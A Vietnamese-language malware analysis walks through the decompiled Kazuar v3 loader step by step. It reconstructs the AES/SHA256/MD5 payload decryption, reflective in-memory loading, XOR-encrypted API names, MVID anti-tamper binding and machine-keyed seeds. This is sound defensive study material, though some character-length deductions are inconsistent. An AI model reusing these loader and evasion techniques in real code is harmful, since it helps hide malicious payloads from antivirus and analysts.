# KAZUAR V3 LOADER — FLOW PHÂN TÍCH TỪNG BƯỚC

## Cách đọc tài liệu này

Tài liệu này đi theo đúng thứ tự bạn sẽ khám phá khi mở file trong ILSpy — từ entry point đến logic sâu nhất. Mỗi bước gồm:

- **Nhìn gì**: dòng code nào quan trọng
- **Pattern**: mẫu nhận diện
- **Suy luận**: tại sao kết luận như vậy
- **Kết luận**: tóm tắt chức năng thực

---

## Bước 0: Mindset — Quy tắc vàng

Toàn bộ tên hàm, biến, class đều là **chuỗi vô nghĩa** do obfuscation tool tạo ra — `EeseOleAscaUtcent`, `GaldpadngiPoro`, `VegeAtjovePprongpe`... Đây KHÔNG phải ngôn ngữ nào cả.

> **QUY TẮC VÀNG: BỎ QUA TÊN, ĐỌC HÀNH VI.**

Với mỗi hàm, chỉ cần trả lời 3 câu hỏi:

1. Hàm này **NHẬN gì** vào? (parameters)
2. Hàm này **TRẢ RA gì**? (return type)
3. Bên trong nó **LÀM GÌ** với dữ liệu? (logic)

---

## Bước 1: Tìm điểm bắt đầu — `EeseOleAscaUtcent`

### Cách tìm

Trong ILSpy, tìm hàm `public` trong class chính, nhận nhiều tham số và có logic phức tạp — đó thường là entry point.

### Nhìn vào signature

```csharp
public unsafe void EeseOleAscaUtcent(
    string DomonokDindesi,       // một chuỗi string
    byte[] TacGesynfiGesex,      // một mảng byte
    string LomsLutDetsRstws,     // một chuỗi string
    bool RerenconGewoge,         // 3 cờ bool
    bool IlutsChpeAutypetm,
    bool StrkGechconDrm)
```

**Pattern nhận ra**: hàm nhận `byte[]` + nhiều `string` + nhiều `bool` → đây là hàm điều phối (orchestrator), không phải hàm tính toán.

### Nhìn vào logic bên trong

**Phần 1 — Ghép chuỗi seed:**

```csharp
string text  = RerenconGewoge    ? OsticalHionerte.CesesouiScuCia() : string.Empty;
string text2 = StrkGechconDrm    ? OsticalHionerte.SletcleEsedBar() : string.Empty;
string text3 = IlutsChpeAutypetm ? OsticalHionerte.DalioncaleDsat() : string.Empty;
string sitrchamrBlesod = string.Join("", text3, text2, text, LomsLutDetsRstws);
```

**Suy luận**: 3 cờ bool quyết định có lấy 3 chuỗi từ máy không (domain? tên máy? tên user?). Ghép lại thành 1 chuỗi `sitrchamrBlesod` — đây là **seed** cho quá trình giải mã. Seed phụ thuộc vào máy nạn nhân → payload chỉ giải mã được trên đúng máy đích.

**Phần 2 — Dòng quan trọng nhất:**

```csharp
byte[] array = RamGuegealVonu.GaldpadngiPoro(sitrchamrBlesod, TacGesynfiGesex);
```

**Suy luận**:
- Nhận: `string` (seed) + `byte[]` (payload mã hóa)
- Trả về: `byte[]`
- → Đây rõ ràng là hàm **GIẢI MÃ** — biến byte[] mã hóa thành byte[] plaintext

**Phần 3 — Load assembly:**

```csharp
Assembly assembly = OsticalHionerte.BlemVagondto(array);
```

**Suy luận**: `Assembly` là kiểu .NET chứa code thực thi. `array` là kết quả giải mã. → Malware giải mã payload thành DLL rồi **nạp vào bộ nhớ** để chạy.

**Phần 4 — Tìm và gọi hàm trong assembly đã nạp:**

```csharp
// Giải mã 3 tên Type ứng viên
string[] candidateTypeNames = new string[]
{
    SetelpSvonseluee.CorrypanEncalle(new int[]{...}, 7),
    SetelpSvonseluee.CorrypanEncalle(new int[]{...}, 7),
    SetelpSvonseluee.CorrypanEncalle(new int[]{...}, 7)
};

// Thử từng tên cho đến khi tìm được Type hợp lệ
Type targetType = null;
foreach (string typeName in candidateTypeNames)
{
    targetType = OsticalHionerte.RevePrsamedXddd(assembly, typeName);
    if (targetType != null) break;
}
```

**Pattern nhận ra**: thử 3 tên khác nhau → cho thấy malware hỗ trợ nhiều phiên bản payload (tên class có thể khác nhau giữa các phiên bản). Đây là kỹ thuật **forward compatibility**.

```csharp
// Lấy method và chạy trên thread mới
calorepVarsterer.SowhorComSalwiop = targetType.GetMethod(methodName, bindingFlags);
Thread thread = OsticalHionerte.VacePgesfGura(...);
```

**Suy luận**: tạo thread mới để chạy code đã giải mã → tách biệt khỏi thread chính, khó debug hơn.

### Kết luận Bước 1

`EeseOleAscaUtcent` là **điều phối viên**:
1. Thu thập thông tin máy → tạo seed
2. Gọi `GaldpadngiPoro` để giải mã payload
3. Load DLL đã giải mã vào bộ nhớ
4. Tìm hàm entry trong DLL đó và chạy trên thread mới

**Hàm cần đi sâu tiếp**: `GaldpadngiPoro` (hàm giải mã chính)

---

## Bước 2: Hàm giải mã chính — `GaldpadngiPoro`

### Nhìn vào signature

```csharp
public static byte[] GaldpadngiPoro(string SitrchamrBlesod, byte[] GerasbioSexpaympra)
```

**Input**: string (seed) + byte[] (encrypted payload)
**Output**: byte[] (decrypted data)
→ Xác nhận: đây là hàm giải mã.

### Nhìn vào logic — Chia thành 3 phần

**Phần 1 — Tạo stream input/output:**

```csharp
using TvitisDjepepa inputStream  = new TvitisDjepepa(GerasbioSexpaympra);
using TvitisDjepepa outputStream = new TvitisDjepepa();
```

**Pattern nhận ra**: `TvitisDjepepa` được dùng 2 cách:
- `new TvitisDjepepa(byte[])` → MemoryStream chứa dữ liệu có sẵn (input)
- `new TvitisDjepepa()` → MemoryStream rỗng (output)
→ `TvitisDjepepa` = **MemoryStream**

**Phần 2 — Tạo AES object:**

```csharp
using VegeAtjovePprongpe keyProvider = SertyRetsSiss(SitrchamrBlesod);
```

**Suy luận**: truyền seed vào, nhận lại một object `VegeAtjovePprongpe`. Object này sẽ được dùng để tạo crypto stream → đây là **AES object đã cấu hình**. Cần đi vào `SertyRetsSiss` để hiểu chi tiết.

**Phần 3 — Pipeline giải mã (dòng quan trọng nhất):**

```csharp
using (SisVialSecei decryptStream = new SisVialSecei(
    inputStream.PpattinssRet(), cryptoKey, cryptoIv))
{
    using SesmsemaltDetpltest decompressStream = new SesmsemaltDetpltest(
        decryptStream.PpattinssRet(), streamMode);

    while (true)
    {
        int bytesRead = decompressStream.PutetfypatEresl(buffer, 0, buffer.Length);
        if (bytesRead != 0)
        {
            outputStream.PmeGegentMpa(buffer, 0, bytesRead);
            continue;
        }
        break;
    }
}
```

**Pattern nhận ra — Stream lồng nhau:**

```
SisVialSecei bọc inputStream         → layer 1: giải mã
SesmsemaltDetpltest bọc decryptStream → layer 2: giải nén
```

**Suy luận tên**:
- `SisVialSecei` nhận (stream, key, iv) → **CryptoStream** (stream giải mã)
- `SesmsemaltDetpltest` nhận (stream, mode) → **DeflateStream** (stream giải nén)
- Vòng while đọc từ decompressStream ghi vào outputStream → **pump pattern** chuẩn của .NET stream

**Hình dung pipeline:**

```
[Encrypted bytes] → MemoryStream → CryptoStream (AES decrypt) → DeflateStream (inflate) → MemoryStream → [Plaintext]
```

Dữ liệu chảy qua 2 ống nối tiếp: ống 1 giải mã, ống 2 giải nén. Chỉ cần "mở vòi" (đọc từ ống cuối), dữ liệu tự động chảy ngược qua cả 2 ống.

### Kết luận Bước 2

`GaldpadngiPoro` thực hiện:
1. Gọi `SertyRetsSiss(seed)` → tạo AES object có Key + IV
2. Bọc encrypted payload trong CryptoStream (giải mã AES)
3. Bọc tiếp trong DeflateStream (giải nén)
4. Đọc kết quả ra byte[]

**Hàm cần đi sâu tiếp**: `SertyRetsSiss` (cách tạo AES)

---

## Bước 3: Hàm tạo AES — `SertyRetsSiss`

### Nhìn vào signature

```csharp
private static VegeAtjovePprongpe SertyRetsSiss(string ExtneVervTtrcoret)
```

**Input**: string (seed)
**Output**: `VegeAtjovePprongpe` (object — sẽ xác định là AES)

### Nhìn vào logic — 4 phần rõ ràng

**Phần 1 — Tạo AES instance:**

```csharp
string algorithmTypeName = SetelpSvonseluee.CorrypanEncalle(
    new int[] { -2085494648, -1512002012, ... }, 37);
VegeAtjovePprongpe algorithmType = VegeAtjovePprongpe.UtrmalalucMongole(algorithmTypeName);

string createMethodName = SetelpSvonseluee.CorrypanEncalle(
    new int[] { -1046326422, ... }, 6);
VegeAtjovePprongpe cipherInstance = algorithmType.VackdalRalulst(createMethodName);
```

**Pattern nhận ra — Reflection pattern:**

```
CorrypanEncalle(mảng_int, số) → giải mã ra tên string
UtrmalalucMongole(tên)        → Type.GetType(tên)        → lấy kiểu
VackdalRalulst(tên)           → Activator.CreateInstance  → tạo object
```

Đây là pattern **Reflection** lặp đi lặp lại xuyên suốt code: giải mã tên API bằng XOR → gọi API qua Reflection. Mục đích: giấu tên "RijndaelManaged" (AES) khỏi static analysis của antivirus.

**Suy luận tên API**: `CorrypanEncalle(..., 37)` → output 37 ký tự. Tên nào trong .NET crypto dài 37 ký tự?
- `"System.Security.Cryptography.RijndaelManaged"` = đếm = **46** ký tự → không khớp
- `"System.Security.Cryptography.Aes"` = **36** ký tự → gần

Thực tế, 37 là `outputLength` (số byte output), không phải độ dài tên trực tiếp. Nhưng từ ngữ cảnh (tạo cipher instance, dùng Key/IV/Mode/Padding), ta biết đây là **AES/Rijndael**.

**Phần 2 — Dẫn xuất Key và IV:**

```csharp
byte[] keyBytes = WingmitDiokonem(ExtneVervTtrcoret);
byte[] ivBytes  = StcmbecconRssbjecti(ExtneVervTtrcoret);
```

**Pattern nhận ra**: hai hàm cùng nhận seed string, cùng trả về `byte[]`, nhưng là 2 hàm khác nhau → tạo 2 giá trị khác nhau từ cùng input. Trong context AES, 2 giá trị cần thiết là **Key** và **IV**.

Câu hỏi: hàm nào là Key, hàm nào là IV? → Cần đi vào từng hàm (Bước 4).

**Phần 3 — Load enum values:**

```csharp
// 2 enum type với tên dài ~40 ký tự
VegeAtjovePprongpe enumType1 = VegeAtjovePprongpe.UtrmalalucMongole(enumType1Name);
VegeAtjovePprongpe enumType2 = VegeAtjovePprongpe.UtrmalalucMongole(enumType2Name);

// Lấy giá trị enum: 8 ký tự và 3 ký tự
object enumValue1 = enumType1.VatistdeaFid(
    SetelpSvonseluee.CorrypanEncalle(new int[]{...}, 8));  // 8 chars
object enumValue2 = enumType2.VatistdeaFid(
    SetelpSvonseluee.CorrypanEncalle(new int[]{...}, 3));  // 3 chars
```

**Suy luận bằng kích thước**:
- Enum type 40 ký tự + value 8 ký tự → `PaddingMode.ISO10126` (tên enum = `"System.Security.Cryptography.PaddingMode"` = 40 chars, value `"ISO10126"` = 8 chars)
- Enum type 39 ký tự + value 3 ký tự → `CipherMode.CBC` (tên enum = `"System.Security.Cryptography.CipherMode"` = 39 chars, value `"CBC"` = 3 chars)

**Phần 4 — Gán properties:**

```csharp
cipherInstance.PancocGetetan("Padding_7chars", enumValue1);  // .Padding = ISO10126
cipherInstance.PancocGetetan("Mode_4chars",    enumValue2);  // .Mode = CBC
cipherInstance.PancocGetetan("Key_3chars",     keyBytes);    // .Key = ...
cipherInstance.PancocGetetan("IV_2chars",      ivBytes);     // .IV = ...
```

**Pattern nhận ra**: `PancocGetetan` = set property qua Reflection. Gọi 4 lần = set 4 properties. Suy luận tên property từ độ dài:
- 7 chars → `"Padding"`
- 4 chars → `"Mode"`
- 3 chars → `"Key"`
- 2 chars → `"IV"`

### Kết luận Bước 3

`SertyRetsSiss` tạo AES object hoàn chỉnh:

| Thành phần | Giá trị | Cách suy ra |
|-----------|---------|-------------|
| Algorithm | RijndaelManaged (AES) | Context: tạo cipher với Key/IV/Mode/Padding |
| Key | `WingmitDiokonem(seed)` | Property name 3 chars = "Key" |
| IV | `StcmbecconRssbjecti(seed)` | Property name 2 chars = "IV" |
| Mode | CBC | Enum value 3 chars = "CBC" |
| Padding | ISO10126 | Enum value 8 chars = "ISO10126" |

**Hàm cần đi sâu tiếp**: `WingmitDiokonem` và `StcmbecconRssbjecti` (xác định thuật toán hash)

---

## Bước 4: Hàm hash — `WingmitDiokonem` và `StcmbecconRssbjecti`

### Hai hàm có cấu trúc GIỐNG HỆT nhau

So sánh song song:

| | WingmitDiokonem (→ Key) | StcmbecconRssbjecti (→ IV) |
|---|---|---|
| Input | `string` (seed) | `string` (seed) |
| Output | `byte[]` | `byte[]` |
| Bước 1 | `Encoding.UTF8.GetBytes(seed)` | `Encoding.UTF8.GetBytes(seed)` |
| Bước 2 | `CorrypanEncalle(..., 35)` → tên hash | `CorrypanEncalle(..., 32)` → tên hash |
| Bước 3 | `UtrmalalucMongole(tên)` → Type | `UtrmalalucMongole(tên)` → Type |
| Bước 4 | `VackdalRalulst("Create")` → instance | `VackdalRalulst("Create")` → instance |
| Bước 5 | `GenctonchdHorveredee("ComputeHash", input)` | `GenctonchdHorveredee("ComputeHash", input)` |

**Pattern nhận ra**: cùng pattern Reflection — giải mã tên hash → tạo instance → gọi `ComputeHash`. Chỉ khác **tên hash algorithm** (mảng int[] khác nhau, outputLength khác nhau).

### Suy luận thuật toán hash — KHÔNG CẦN giải mã XOR

Đây là điểm mấu chốt. Bạn KHÔNG cần giải mã chuỗi XOR để biết thuật toán hash. Dùng **suy luận kích thước**:

**AES-256 yêu cầu:**
- Key = **32 bytes** (256 bit)
- IV = **16 bytes** (= block size = 128 bit)

**Các hash algorithm trong .NET và output size:**
- MD5 → **16 bytes**
- SHA1 → 20 bytes
- SHA256 → **32 bytes**
- SHA384 → 48 bytes
- SHA512 → 64 bytes

**Ghép lại:**
- `WingmitDiokonem` tạo **Key** (cần 32 bytes) → chỉ có **SHA256** cho đúng 32 bytes
- `StcmbecconRssbjecti` tạo **IV** (cần 16 bytes) → chỉ có **MD5** cho đúng 16 bytes

Không có cách sắp xếp nào khác hợp lệ:
- MD5 (16 bytes) không thể là Key của AES-256 (cần 32 bytes)
- SHA256 (32 bytes) không thể là IV (cần 16 bytes)

### Cross-check bằng outputLength

- `CorrypanEncalle(..., 35)` cho WingmitDiokonem → 35 ký tự
  - `"System.Security.Cryptography.SHA256"` = **35 chars** ✓
- `CorrypanEncalle(..., 32)` cho StcmbecconRssbjecti → 32 ký tự
  - `"System.Security.Cryptography.MD5"` = **32 chars** ✓

### Nhận diện Reflection pattern chi tiết

Nhìn vào code WingmitDiokonem:

```csharp
// "Create" = 6 ký tự → VackdalRalulst = gọi static method
VegeAtjovePprongpe hashInstance = hashType.VackdalRalulst(createMethodName);

// "ComputeHash" = 11 ký tự → GenctonchdHorveredee = gọi instance method có return value
return hashInstance.GenctonchdHorveredee<byte[]>(computeMethodName, new object[] { inputBytes });
```

Ánh xạ Reflection wrapper:

| Tên obfuscated | Chức năng .NET thực | Giải thích |
|---|---|---|
| `UtrmalalucMongole(string)` | `Type.GetType(string)` | Load kiểu từ tên |
| `VackdalRalulst(string)` | Gọi static method (vd: `SHA256.Create()`) | Tạo instance |
| `GenctonchdHorveredee<T>(string, object[])` | Gọi instance method có return | Gọi `ComputeHash(bytes)` |
| `PancocGetetan(string, object)` | Set property | Gán Key, IV, Mode, Padding |
| `VatistdeaFid(string)` | Get static field/property | Đọc giá trị enum |

### Kết luận Bước 4

```
Key = SHA256(UTF8.GetBytes(seed))  →  32 bytes
IV  = MD5(UTF8.GetBytes(seed))     →  16 bytes
```

---

## Bước 5: Hệ thống XOR giải mã chuỗi — `CorrypanEncalle` → `OpanduplldGessegeq` → `GenermprveVennoli`

### Tại sao cần phân tích phần này

Mọi tên API (.NET) trong code đều bị mã hóa XOR. Mỗi khi malware cần gọi API, nó gọi `CorrypanEncalle(mảng_int, outputLength)` để giải mã tên ra string. Đây là **lớp obfuscation** — mục đích giấu tên API khỏi antivirus.

### 5a. CorrypanEncalle — Wrapper đơn giản

File upload trống, nhưng từ code gọi trong các hàm khác, ta biết signature:

```csharp
public static string CorrypanEncalle(int[] encodedInts, int outputLength)
{
    byte[] bytes = OpanduplldGessegeq(SeLLAduluterie, encodedInts, outputLength);
    return Encoding.UTF8.GetString(bytes);
}
```

**Chức năng**: gọi `OpanduplldGessegeq` (logic thực), rồi convert bytes → UTF-8 string.

### 5b. OpanduplldGessegeq — Logic XOR chính

**Nhìn vào signature:**

```csharp
[MethodImpl(MethodImplOptions.NoInlining)]
public static byte[] OpanduplldGessegeq(uint globalKey, int[] encodedInts, int outputLength)
```

**Pattern nhận ra**: `NoInlining` → bắt buộc hàm này không được inline bởi compiler. Tại sao? Vì bên trong dùng `StackFrame(2)` — cần call stack chính xác. Nếu bị inline, StackFrame sẽ trỏ sai.

**Logic chia thành 5 bước:**

```csharp
// BƯỚC 1: Lấy MVID (Module GUID) của file DLL — 16 bytes
byte[] mvidBytes = new StackFrame(2).GetMethod().Module.ModuleVersionId.ToByteArray();
```

**Suy luận**: `StackFrame(2)` = lấy hàm cách 2 tầng trong call stack (hàm gọi hàm gọi hàm này). `.Module.ModuleVersionId` = GUID duy nhất của file DLL. Đây là kỹ thuật **anti-tampering**: nếu ai đó sửa file DLL → MVID thay đổi → XOR key thay đổi → giải mã sai → crash.

```csharp
// BƯỚC 2: Nén 16 bytes GUID thành 1 số uint32
uint part0 = BitConverter.ToUInt32(mvidBytes, 0);
uint part1 = BitConverter.ToUInt32(mvidBytes, 4);
uint part2 = BitConverter.ToUInt32(mvidBytes, 8);
uint part3 = BitConverter.ToUInt32(mvidBytes, 12);
uint mvidKey = part0 ^ part1 ^ part2 ^ part3;
```

**Suy luận**: chia 16 bytes thành 4 nhóm 4 bytes, XOR lại thành 1 số 32-bit. Đây là cách **nén hash** — giữ entropy từ toàn bộ GUID trong 1 số.

```csharp
// BƯỚC 3: Tạo seed riêng cho chuỗi này
uint seed = (uint)encodedInts[0] ^ globalKey ^ mvidKey;
```

**Suy luận**: phần tử đầu tiên (`encodedInts[0]`) KHÔNG phải data — nó là **key material**. XOR với globalKey (hằng số) và mvidKey (từ DLL) → tạo seed duy nhất cho chuỗi này.

```csharp
// BƯỚC 4: Giải mã từng phần tử từ index 1
for (int i = 1; i < encodedInts.Length; i++)
{
    uint keystream = GenermprveVennoli(seed, i);
    encodedInts[i] ^= (int)keystream;
}
```

**Pattern nhận ra — Stream cipher pattern:**
- Với mỗi vị trí `i`, tạo 1 giá trị keystream từ `(seed, i)`
- XOR phần tử tại vị trí đó với keystream
- → Đây là **stream cipher**: key stream phụ thuộc vị trí, XOR để encrypt/decrypt

```csharp
// BƯỚC 5: Trích kết quả
const int headerOffset = 4;  // bỏ 4 bytes đầu (phần tử 0 là key, không phải data)
byte[] decryptedBytes = new byte[outputLength];
Buffer.BlockCopy(encodedInts, headerOffset, decryptedBytes, 0, decryptedBytes.Length);
```

**Suy luận**: `BlockCopy` từ offset 4 → bỏ phần tử đầu tiên (4 bytes = 1 int). `outputLength` xác định chính xác bao nhiêu bytes cần lấy — phần dư bị bỏ.

### 5c. GenermprveVennoli — Key stream generator

```csharp
public static uint GenermprveVennoli(uint seed, int index)
{
    int state1 = index * (int)EsorsonddvCtaind + (int)seed;
    int state2 = (state1 ^ (state1 >>> 8)) + (int)StsIcettenEvioodg;
    int state3 = (state2 ^ (state2 << 8)) * (int)CosoRareerrc;
    return (uint)(state3 ^ (state3 >>> 8));
}
```

**Pattern nhận ra — Pseudo-Random Function (PRF):**

```
state1 = index × C₁ + seed       ← linear combination (giống LCG)
state2 = mix(state1) + C₂        ← bit mixing + offset
state3 = mix(state2) × C₃        ← bit mixing + multiply
return   mix(state3)              ← final mixing
```

Mỗi bước dùng 3 kỹ thuật:
- **Nhân/cộng** → trộn bit ở mức số học
- **XOR** → trộn bit ở mức logic
- **Shift (>>> 8, << 8)** → di chuyển bit giữa các byte

**Tính chất quan trọng**: cùng `(seed, index)` luôn cho cùng output → **deterministic**. Đây là yêu cầu bắt buộc — nếu random thực, không giải mã lại được.

3 hằng số `C₁, C₂, C₃` lấy từ Static Constructor (Bước 6).

### Kết luận Bước 5

Hệ thống XOR gồm 3 tầng:

```
CorrypanEncalle(int[], length)
  └─→ OpanduplldGessegeq(globalKey, int[], length)
        ├─ Lấy MVID → chống tamper
        ├─ Tạo seed = int[0] ⊕ globalKey ⊕ MVID
        └─ Với mỗi i: int[i] ⊕= GenermprveVennoli(seed, i)
                                    └─ PRF tạo keystream từ (seed, i)
```

---

## Bước 6: Hằng số — `SetelpSvonseluee` Static Constructor

```csharp
static SetelpSvonseluee()
{
    SeLLAduluterie    = 1883610031u;
    EsorsonddvCtaind  = 0xC56CE1E2u ^ SeLLAduluterie;
    StsIcettenEvioodg = 0x18A6860B  ^ SeLLAduluterie;
    CosoRareerrc      = 0x6B135F46  ^ SeLLAduluterie;
}
```

**Pattern nhận ra — Hằng số bị XOR:**

Chỉ `SeLLAduluterie` là giá trị trực tiếp. 3 hằng số còn lại bị XOR với nó → obfuscation thêm 1 lớp. Khi chạy:

```
SeLLAduluterie    = 1883610031
EsorsonddvCtaind  = 0xC56CE1E2 ^ 1883610031 = 1448092653
StsIcettenEvioodg = 0x18A6860B ^ 1883610031 = 1570517604
CosoRareerrc      = 0x6B135F46 ^ 1883610031 = 914389161
```

**Vai trò:**
- `SeLLAduluterie` → global key cho XOR decrypt (truyền vào `OpanduplldGessegeq`)
- `EsorsonddvCtaind` → hằng số C₁ trong `GenermprveVennoli` (nhân với index)
- `StsIcettenEvioodg` → hằng số C₂ trong `GenermprveVennoli` (cộng)
- `CosoRareerrc` → hằng số C₃ trong `GenermprveVennoli` (nhân)

---

## Tổng hợp: Hai lớp kiến trúc

### Lớp 1 — Turla tự chế (mục đích: CHE GIẤU)

| Thành phần | Hàm | Chức năng |
|-----------|-----|-----------|
| Hằng số XOR | `SetelpSvonseluee` static ctor | Cung cấp seed + 3 hằng số cho PRF |
| Key stream | `GenermprveVennoli` | PRF tạo keystream từ (seed, index) |
| XOR decrypt | `OpanduplldGessegeq` | Stream cipher giải mã int[] → byte[] |
| XOR wrapper | `CorrypanEncalle` | Chuyển byte[] → UTF-8 string |
| Anti-tamper | MVID trong `OpanduplldGessegeq` | Khóa XOR key vào file DLL gốc |
| Reflection | `VegeAtjovePprongpe` | Gọi .NET API gián tiếp qua tên string |

### Lớp 2 — Có sẵn, chuẩn công nghiệp (mục đích: MÃ HÓA THỰC SỰ)

| Thành phần | Hàm gọi | Thuật toán thực |
|-----------|---------|----------------|
| Hash → Key | `WingmitDiokonem(seed)` | SHA256 (32 bytes) |
| Hash → IV | `StcmbecconRssbjecti(seed)` | MD5 (16 bytes) |
| Mã hóa | CryptoStream trong `GaldpadngiPoro` | AES-256-CBC, ISO10126 padding |
| Nén | DeflateStream trong `GaldpadngiPoro` | Raw Deflate (RFC 1951) |

### Pipeline hoàn chỉnh — Viết gọn

```
Input:  seed = "2337973361", payload = byte[] (encrypted)

Key  = SHA256(UTF8(seed))           →  32 bytes
IV   = MD5(UTF8(seed))              →  16 bytes
dec  = AES-256-CBC.Decrypt(payload, Key, IV)
dec  = RemovePadding_ISO10126(dec)
out  = RawInflate(dec)              →  PE/DLL plaintext

Output: out
```

Hoặc 1 dòng toán học:

```
P = Inflate( Unpad( AES⁻¹_CBC(payload, SHA256(seed), MD5(seed)) ) )
```

### Mối quan hệ giữa 2 lớp

Lớp tự chế **bọc bên ngoài** lớp chuẩn. Nếu bỏ toàn bộ lớp 1, code chỉ còn:

```csharp
var aes = Aes.Create();
aes.Key = SHA256.Create().ComputeHash(Encoding.UTF8.GetBytes(seed));
aes.IV = MD5.Create().ComputeHash(Encoding.UTF8.GetBytes(seed));
aes.Mode = CipherMode.CBC;
aes.Padding = PaddingMode.ISO10126;
// ... decrypt + inflate
```

Nhưng viết thẳng như vậy, antivirus sẽ **phát hiện ngay** (thấy tên `Aes`, `SHA256`, `MD5`, `CryptoStream`...). Lớp 1 giấu tất cả tên này bằng XOR + Reflection → antivirus không tìm thấy gì.

---

## Phụ lục: Pattern chung để nhận diện

### Pattern 1 — Reflection chain (xuất hiện 10+ lần)

```csharp
string name = CorrypanEncalle(int[], length);     // XOR decrypt tên
Type type = UtrmalalucMongole(name);               // Type.GetType()
object instance = VackdalRalulst(methodName);       // .Create() hoặc new
result = GenctonchdHorveredee(methodName, args);    // .ComputeHash(), .Read()
PancocGetetan(propertyName, value);                 // .Key = ..., .Mode = ...
```

Mỗi khi thấy chuỗi này → malware đang gọi 1 API .NET mà tên bị XOR.

### Pattern 2 — Suy luận bằng kích thước

Khi không giải mã được XOR, dùng kích thước để suy ngược:

| Kích thước | Khả năng |
|-----------|----------|
| Output 32 bytes dùng làm Key | SHA256 |
| Output 16 bytes dùng làm IV | MD5 |
| Enum value 3 chars trong crypto context | "CBC" |
| Enum value 8 chars trong crypto context | "ISO10126" |
| Property name 3 chars set byte[] lên cipher | "Key" |
| Property name 2 chars set byte[] lên cipher | "IV" |
| Property name 7 chars set enum lên cipher | "Padding" |
| Property name 4 chars set enum lên cipher | "Mode" |

### Pattern 3 — Stream pipeline (Bước 2)

```csharp
using CryptoStream(...) {
    using DeflateStream(cryptoStream) {
        while (read > 0) write;
    }
}
```

Stream lồng nhau = pipeline xử lý. Dữ liệu chảy từ trong ra ngoài.

### Pattern 4 — Anti-analysis techniques

| Kỹ thuật | Vị trí | Mục đích |
|---------|--------|----------|
| Obfuscated names | Toàn bộ | Làm chậm analyst |
| XOR encrypted strings | `CorrypanEncalle` | Giấu tên API |
| Reflection | `VegeAtjovePprongpe` | Tránh static detection |
| MVID binding | `OpanduplldGessegeq` | Chống patch/tamper |
| NoInlining attribute | `OpanduplldGessegeq` | Đảm bảo StackFrame chính xác |
| Thread mới | `EeseOleAscaUtcent` | Tách execution context |
| Seed từ machine info | `EeseOleAscaUtcent` | Payload chỉ chạy trên máy đích |
